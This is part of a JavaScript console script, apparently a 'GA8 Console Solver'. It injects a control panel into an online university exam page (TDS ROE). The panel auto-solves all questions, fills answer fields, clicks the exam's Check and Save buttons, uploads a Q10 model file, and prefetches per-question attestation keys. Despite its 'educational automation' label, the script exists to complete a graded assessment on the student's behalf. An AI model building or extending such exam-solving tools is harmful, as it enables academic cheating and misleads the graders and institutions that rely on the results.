      <div class="ga8-prog">
        <div class="ga8-prog-row"><span>Progress</span><span><b id="ga8-prog-n">0</b> / ${Q_CONFIG.length} solved</span></div>
        <div class="ga8-bar"><i id="ga8-prog-bar"></i></div>
      </div>
      <div class="ga8-status" id="ga8-status">Loading…</div>

      <div class="ga8-body">
        <details class="ga8-help">
          <summary>New here? Quick start (30 seconds)</summary>
          <div class="ga8-help-body">
            <b>1 · Get a free AI Pipe token</b> <span style="opacity:.8">(only Q5 needs it)</span>
            <ol>
              <li>Open <a href="https://aipipe.org/login" target="_blank" rel="noopener">aipipe.org/login</a> in a new tab</li>
              <li>Sign in with your <b>IITM email</b> (Google login)</li>
              <li>Copy the <b>token</b> shown on your dashboard</li>
              <li>Paste it when this solver asks (it's remembered for the session)</li>
            </ol>
            <b>2 · Run it</b>
            <ol>
              <li>Click <b>▶ Solve All</b> below — it fills every answer box on the page</li>
              <li>Watch each card turn <span style="color:#34d399">green ✓</span> (Q2 pauses ~15 s for image OCR)</li>
              <li>On the exam page, click each question's <b>Check</b>, then <b>Save</b></li>
            </ol>
            <b>Tips:</b> run single questions with the cards above Solve All. Q1/Q2 have limited checks/24h.
            <b>Q10:</b> train on a free GPU (Colab), then click <b>📂 Upload Q10 model.json</b> below — it checks the ≤260-byte budget and uploads it for you.
          </div>
        </details>

        ${cardsHTML}

        <button class="ga8-solveall" data-q="all">▶ Solve All</button>

        <div class="ga8-actions">
          <button class="ga8-act save" id="ga8-saveall" title="Click every Save button on the exam page">💾 Save All</button>
          <button class="ga8-act check" id="ga8-checkall" title="Click every Check button — uses limited grader checks">✓ Check All</button>
          <button class="ga8-act wide" id="ga8-copy" title="Copy all filled answers to clipboard as a backup">📋 Copy All Answers</button>
          <button class="ga8-act wide" id="ga8-q10upload" title="Validate your trained model.json and upload it to Q10">📂 Upload Q10 model.json</button>
        </div>

        <details class="ga8-logwrap">
          <summary>Console log</summary>
          <div id="ga8-log"></div>
        </details>
      </div>

      <div class="ga8-foot">
        Built with <span class="heart">♥</span> by <b>Gaurav Tomar</b> · <b>“GT Indian”</b> 🇮🇳<br>
        <a href="https://www.linkedin.com/in/gaurav-tomar-630b2a316/" target="_blank" rel="noopener">LinkedIn</a> ·
        <a href="https://github.com/GyaanFlow" target="_blank" rel="noopener">GitHub</a> ·
        <a href="https://github.com/GyaanFlow/tds-roe-solver-t12026" target="_blank" rel="noopener">Solver repo</a><br>
        Educational automation for the TDS ROE · T3 2026.
      </div>
    `;
    document.body.appendChild(panel);

    panel.querySelector(".ga8-x").addEventListener("click", () => panel.remove());

    const logEl = panel.querySelector("#ga8-log");
    window._ga8Log = (msg, type) => {
      log(msg, type);
      const colors = { info: "#7dd3fc", warn: "#fbbf24", error: "#fb7185", success: "#34d399" };
      const escaped = String(msg).replace(/</g, "&lt;").replace(/>/g, "&gt;");
      logEl.innerHTML += `<div style="color:${colors[type] || '#8b91b5'}">${escaped}</div>`;
      logEl.scrollTop = logEl.scrollHeight;
    };

    // ── Per-card status + progress helpers ──
    const solved = new Set();
    const setCard = (id, state, detail) => {
      const card = panel.querySelector(`.ga8-card[data-card="${id}"]`);
      const det = panel.querySelector(`.ga8-detail[data-detail="${id}"]`);
      if (card) card.className = "ga8-card" + (state ? " " + state : "");
      if (det && detail != null) {
        det.textContent = detail;
        det.className = "ga8-detail show" + (state === "done" ? " ok" : state === "fail" ? " err" : "");
      }
      if (state === "done") solved.add(id); else if (state === "running") {/* keep */}
      const n = solved.size;
      const pn = panel.querySelector("#ga8-prog-n"); if (pn) pn.textContent = n;
      const pb = panel.querySelector("#ga8-prog-bar"); if (pb) pb.style.width = Math.round((n / Q_CONFIG.length) * 100) + "%";
    };

    const runCard = async (id) => {
      setCard(id, "running", "working…");
      try {
        const summary = await solveOne(id);
        setCard(id, "done", summary || "done ✓");
        return true;
      } catch (e) {
        setCard(id, "fail", e.message || "failed");
        (window._ga8Log || log)(`${id}: ${e.message}`, "error");
        return false;
      }
    };

    // single-question cards
    panel.querySelectorAll(".ga8-card-main[data-q]").forEach((el) => {
      el.addEventListener("click", () => runCard(el.dataset.q));
    });

    // Solve All
    const allBtn = panel.querySelector(".ga8-solveall");
    allBtn.addEventListener("click", async () => {
      allBtn.disabled = true;
      const orig = allBtn.textContent;
      allBtn.textContent = "⏳ Solving…";
      (window._ga8Log || log)("\n▶ Solve All started", "info");
      for (const id of SOLVE_ALL_ORDER) {
        (window._ga8Log || log)(`\n─── ${id.toUpperCase()} ───`, "info");
        await runCard(id);
        await sleep(300);
      }
      (window._ga8Log || log)(`\n✅ All done — ${solved.size}/${Q_CONFIG.length} ok. Review, then Check/Save on the exam.`, "success");
      allBtn.disabled = false;
      allBtn.textContent = "✅ Done — re-run?";
      setTimeout(() => { allBtn.textContent = orig; }, 4000);
      if (solved.size === Q_CONFIG.length) {
        (window._ga8Log || log)("🎓 Every question solved — one last thing…", "success");
        setTimeout(showGoodbye, 650);
      }
    });

    // ── Click the exam page's own buttons (Save / Check), never the panel's ──
    const clickExamButtons = async (matcher, label) => {
      const L = window._ga8Log || log;
      const cands = [...document.querySelectorAll('button, input[type=button], input[type=submit], [role="button"]')];
      const hits = cands.filter((b) => {
        if (panel.contains(b)) return false;                 // skip our own panel buttons
        if (b.disabled) return false;
        const t = (b.textContent || b.value || "").trim();
        return t && matcher.test(t);
      });
      if (!hits.length) { L(`${label}: no matching buttons found on the page`, "warn"); return 0; }
      let n = 0;
      for (const b of hits) {
        try { b.scrollIntoView({ block: "center" }); b.click(); n++; await sleep(350); } catch (e) {}
      }
      L(`${label}: clicked ${n} button(s)`, "success");
      return n;
    };

    // 💾 Save All — safe, stores every answer
    const saveBtn = panel.querySelector("#ga8-saveall");
    saveBtn.addEventListener("click", async () => {
      saveBtn.disabled = true; const o = saveBtn.textContent; saveBtn.textContent = "💾 Saving…";
      await clickExamButtons(/^\s*save\b/i, "Save All");
      saveBtn.disabled = false; saveBtn.textContent = o;
    });

    // ✓ Check All — spends grader checks, so confirm first (Q1/Q2 are rate-limited)
    const checkBtn = panel.querySelector("#ga8-checkall");
    checkBtn.addEventListener("click", async () => {
      const ok = confirm("Check All clicks the Check button on EVERY question.\n\nThis spends a grader check each — and Q1/Q2 allow only a few checks per 24h.\n\nContinue?");
      if (!ok) return;
      checkBtn.disabled = true; const o = checkBtn.textContent; checkBtn.textContent = "✓ Checking…";
      await clickExamButtons(/^\s*check\b/i, "Check All");
      checkBtn.disabled = false; checkBtn.textContent = o;
    });

    // 📋 Copy All Answers — a backup of everything filled in
    const copyBtn = panel.querySelector("#ga8-copy");
    copyBtn.addEventListener("click", async () => {
      const L = window._ga8Log || log;
      const fields = [...document.querySelectorAll('[id^="q-"]')]
        .filter((el) => "value" in el && el.value);
      const dump = {};
      fields.forEach((el) => { dump[el.id] = el.value; });
      const text = JSON.stringify(dump, null, 2);
      try {
        if (navigator.clipboard && navigator.clipboard.writeText) await navigator.clipboard.writeText(text);
        else { const ta = document.createElement("textarea"); ta.value = text; document.body.appendChild(ta); ta.select(); document.execCommand("copy"); ta.remove(); }
        const o = copyBtn.textContent; copyBtn.textContent = `✓ Copied ${fields.length} answers`;
        setTimeout(() => { copyBtn.textContent = o; }, 2500);
        L(`Copied ${fields.length} answer field(s) to clipboard`, "success");
      } catch (e) { L(`Copy failed: ${e.message}`, "error"); }
    });

    // 📂 Upload + validate the trained Q10 model.json into the exam file input.
    const q10Btn = panel.querySelector("#ga8-q10upload");
    q10Btn.addEventListener("click", () => {
      const L = window._ga8Log || log;
      const picker = document.createElement("input");
      picker.type = "file";
      picker.accept = ".json,application/json";
      picker.style.display = "none";
      document.body.appendChild(picker);
      picker.addEventListener("change", async () => {
        const file = picker.files && picker.files[0];
        picker.remove();
        if (!file) return;
        try {
          const text = await file.text();
          let model;
          try { model = JSON.parse(text); } catch (e) { throw new Error("not valid JSON"); }
          // Structure check.
          if (!model || !Array.isArray(model.layers) || !model.tensors || typeof model.tensors !== "object")
            throw new Error("missing layers[]/tensors{} — is this a trained model.json?");
          // Byte budget, exactly as the grader counts it: per tensor ceil(count*bits/8)+4.
          let bytes = 0, nt = 0;
          for (const t of Object.values(model.tensors)) {
            const count = Array.isArray(t.data) ? t.data.length : 0;
            const bits = Number(t.bits) || 0;
            if (!count || !bits) throw new Error("a tensor is missing data[]/bits");
            bytes += Math.ceil((count * bits) / 8) + 4;
            nt++;
          }
          if (!nt) throw new Error("no tensors in model — not a trained model.json");
          if (!model.layers.length) throw new Error("no layers in model — not a trained model.json");
          L(`Q10: model.json parsed — ${nt} tensors, ${model.layers.length} layers, ${bytes} bytes`, "info");
          if (bytes > 260) { L(`Q10: ✗ ${bytes} bytes > 260 limit — retrain smaller; NOT uploaded`, "error"); return; }
          // Locate the exam's Q10 file input.
          const fileInput = document.getElementById("q-tiniest-brain-server-file") ||
            [...document.querySelectorAll('input[type="file"]')].find((el) => /tiniest|brain|q10/i.test(el.id || el.name || ""));
          if (!fileInput) throw new Error("Q10 file input not found on page (open Q10 first)");
          // Push the File into the input via DataTransfer and fire change.
          const dt = new DataTransfer();
          dt.items.add(new File([text], file.name || "model.json", { type: "application/json" }));
          fileInput.files = dt.files;
          fileInput.dispatchEvent(new Event("input", { bubbles: true }));
          fileInput.dispatchEvent(new Event("change", { bubbles: true }));
          L(`Q10: ✓ ${bytes}/260 bytes, uploaded "${file.name}" → #${fileInput.id}. Now click Check, then Save.`, "success");
          setCard("q10", "done", `model ${bytes}/260 B · uploaded ✓`);
          const o = q10Btn.textContent; q10Btn.textContent = `✓ ${bytes}/260 B uploaded`;
          setTimeout(() => { q10Btn.textContent = o; }, 3500);
        } catch (e) {
          L(`Q10 upload failed: ${e.message}`, "error");
        }
      });
      picker.click();
    });

    // – Minimize / expand
    const minBtn = panel.querySelector(".ga8-min");
    minBtn.addEventListener("click", () => {
      panel.classList.toggle("min");
      minBtn.textContent = panel.classList.contains("min") ? "+" : "–";
    });
  }

  // Back-compat: run a question by id (used by any external caller).
  async function runQuestion(q) {
    const L = window._ga8Log || log;
    if (q === "all") {
      for (const id of SOLVE_ALL_ORDER) {
        L(`\n─── ${id.toUpperCase()} ───`, "info");
        try { await solveOne(id); } catch (e) { L(`${id}: ${e.message}`, "error"); }
        await sleep(300);
      }
      L("\n✅ All done! Review answers, then Check/Save.", "success");
      return;
    }
    try { await solveOne(q); } catch (e) { L(`${q}: ${e.message}`, "error"); }
  }

  // ─── Launch ───
  log("GA8 Console Solver v" + VERSION + " loading...");
  const user = getUser();
  createPanel();
  await prefetch(user);

  const statusEl = document.getElementById("ga8-status");
  if (statusEl) {
    const parts = [`User: ${user.email}`];
    const keys = ["q6", "q7", "q8"].filter(s => _cache[`attest_key_${s}`]);
    if (keys.length) parts.push(`Keys: ${keys.join(",")}`);
    if (_cache.q10?.characters) parts.push(`Q10: ${_cache.q10.characters}`);
    statusEl.textContent = parts.join(" | ");
  }

  (window._ga8Log || log)("Ready! Click a question or Solve All.", "success");
})();
